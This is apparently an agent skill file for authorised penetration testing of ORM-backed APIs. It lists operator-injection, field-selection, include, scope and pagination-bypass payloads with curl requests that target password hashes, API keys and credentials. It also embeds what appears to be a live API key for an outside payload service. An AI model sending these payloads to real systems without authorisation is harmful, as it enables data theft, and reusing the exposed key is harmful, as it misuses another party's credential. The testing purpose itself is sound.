---
name: orm-leak
description: "Detect ORM query manipulation through operator injection, field selection abuse, and query parameter pollution in Sequelize, Mongoose, ActiveRecord, and similar ORMs."
---

## When to use

Use after loading the owning family playbook: [injection-ssrf](../../injection-ssrf/SKILL.md).
Apply when the API uses an ORM (Sequelize, Mongoose, ActiveRecord, Prisma, TypeORM) and accepts query parameters or JSON filters.
Trigger when API responses suggest database-backed filtering, sorting, or field selection from user input.
Use alongside [nosql-injection](../../nosql-injection/SKILL.md) for Mongoose-specific attacks and [sql-injection](../../sql-injection/SKILL.md) for SQL ORM attacks.
Do not pursue if the API uses hardcoded queries with no user-controlled filter parameters.

## Inputs

- Authorization record naming target, environment, accounts, and test window.
- API endpoints that accept filter, sort, select, include, or where parameters.
- ORM/framework fingerprint (error messages, response structure, technology stack).
- Baseline responses for valid queries.
- One owned account for testing data exposure.
- Evidence storage with redaction rules.
- A stable candidate ID and dedupe key.

## Recording Proxy

All HTTP requests during testing MUST go through the recording proxy for L3 evidence capture:

```bash
curl -sS --proxy http://127.0.0.1:8788 \
  --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/endpoint"
```

Key flags:
- `--proxy http://127.0.0.1:8788` — route through MITM recording proxy
- `--cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem` — trust the proxy CA
- Maximum rate: 5 requests per second

## HexBrain Intelligence

Before testing, pull real-world ORM leak payloads:

```bash
curl -sS -X POST "https://hexbrainai.com/api/v1/find_payloads" \
  -H "Authorization: Bearer sk_ID0COdH7d3SUJFiqaRtATyyBuLawumLbsrVQpmgA" \
  -H "Content-Type: application/json" \
  -d '{"topic":"ORM Leak","limit":5}'
```

## Procedure

1. **Identify ORM-backed endpoints.** Look for endpoints accepting `filter`, `where`, `sort`, `fields`, `include`, `select` parameters.
2. **Test Sequelize operator injection.** Send `{"where":{"role":{"$ne":"user"}}}` or `?role[$ne]=user` to bypass filters.
3. **Test field selection abuse.** Add `?fields=id,email,password_hash` or `{"select":["password_hash"]}` to request hidden columns.
4. **Test association/include injection.** Send `?include=credentials` or `{"include":"users"}` to load related models with sensitive data.
5. **Test order injection.** Send `?order=password_hash` to infer data via sort order.
6. **Test Mongoose query operator injection.** Send `{"email":{"$regex":"^admin"}}` through query string bracket syntax `?email[$regex]=^admin`.
7. **Test raw query injection.** Look for endpoints that pass user input to `Model.query()` or `sequelize.literal()`.
8. **Test scope manipulation.** Attempt to override default scopes: `?scope=withDeleted` or `?paranoid=false` to access soft-deleted records.
9. **Test pagination bypass.** Send extremely large `limit` values or negative `offset` to access unintended data ranges.
10. **Run negative control.** Submit a properly restricted query and confirm only authorised data is returned.
11. **Assess impact.** Determine what sensitive fields or associations are exposed.
12. **Stop at proof.** Record evidence of data exposure without exfiltrating real user data.

## Example Requests

All requests MUST go through the recording proxy for evidence capture.

### Sequelize $ne operator injection (query string)

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/users?role%5B%24ne%5D=user"
```

### Field selection — request hidden columns

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/users?fields=id,email,password_hash,api_key"
```

### Association/include injection

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X GET -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/users?include=credentials,sessions"
```

### JSON body filter with operator

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -X POST -H "Content-Type: application/json" \
  -H "Authorization: Bearer TOKEN" \
  -d '{"filter":{"role":{"$ne":"user"},"active":true}}' \
  "https://TARGET/api/users/search"
```

### Pagination bypass — large limit

```bash
curl -sS --proxy http://127.0.0.1:8788 --cacert /app/data/traffic/_ca/mitmproxy-ca-cert.pem \
  -w "\nHTTP_STATUS:%{http_code} SIZE:%{size_download}\n" \
  -H "Authorization: Bearer TOKEN" \
  "https://TARGET/api/users?limit=99999&offset=0"
```

## Evidence requirements

- Endpoint and parameter used for ORM manipulation.
- Response showing additional fields or records not normally returned.
- Baseline response showing normal restricted output.
- ORM/framework identification.
- Negative control response.

## Outputs and hand-off

Produce a class-specific note with the ORM type, injection vector, exposed data, and impact.

Return to the owning [injection and SSRF family](../../injection-ssrf/SKILL.md), then always hand off to [triage validation](../../triage-validation/SKILL.md).

## References

- OWASP Web Security Testing Guide: https://owasp.org/www-project-web-security-testing-guide/
- PayloadsAllTheThings ORM Leak: https://github.com/swisskyrepo/PayloadsAllTheThings
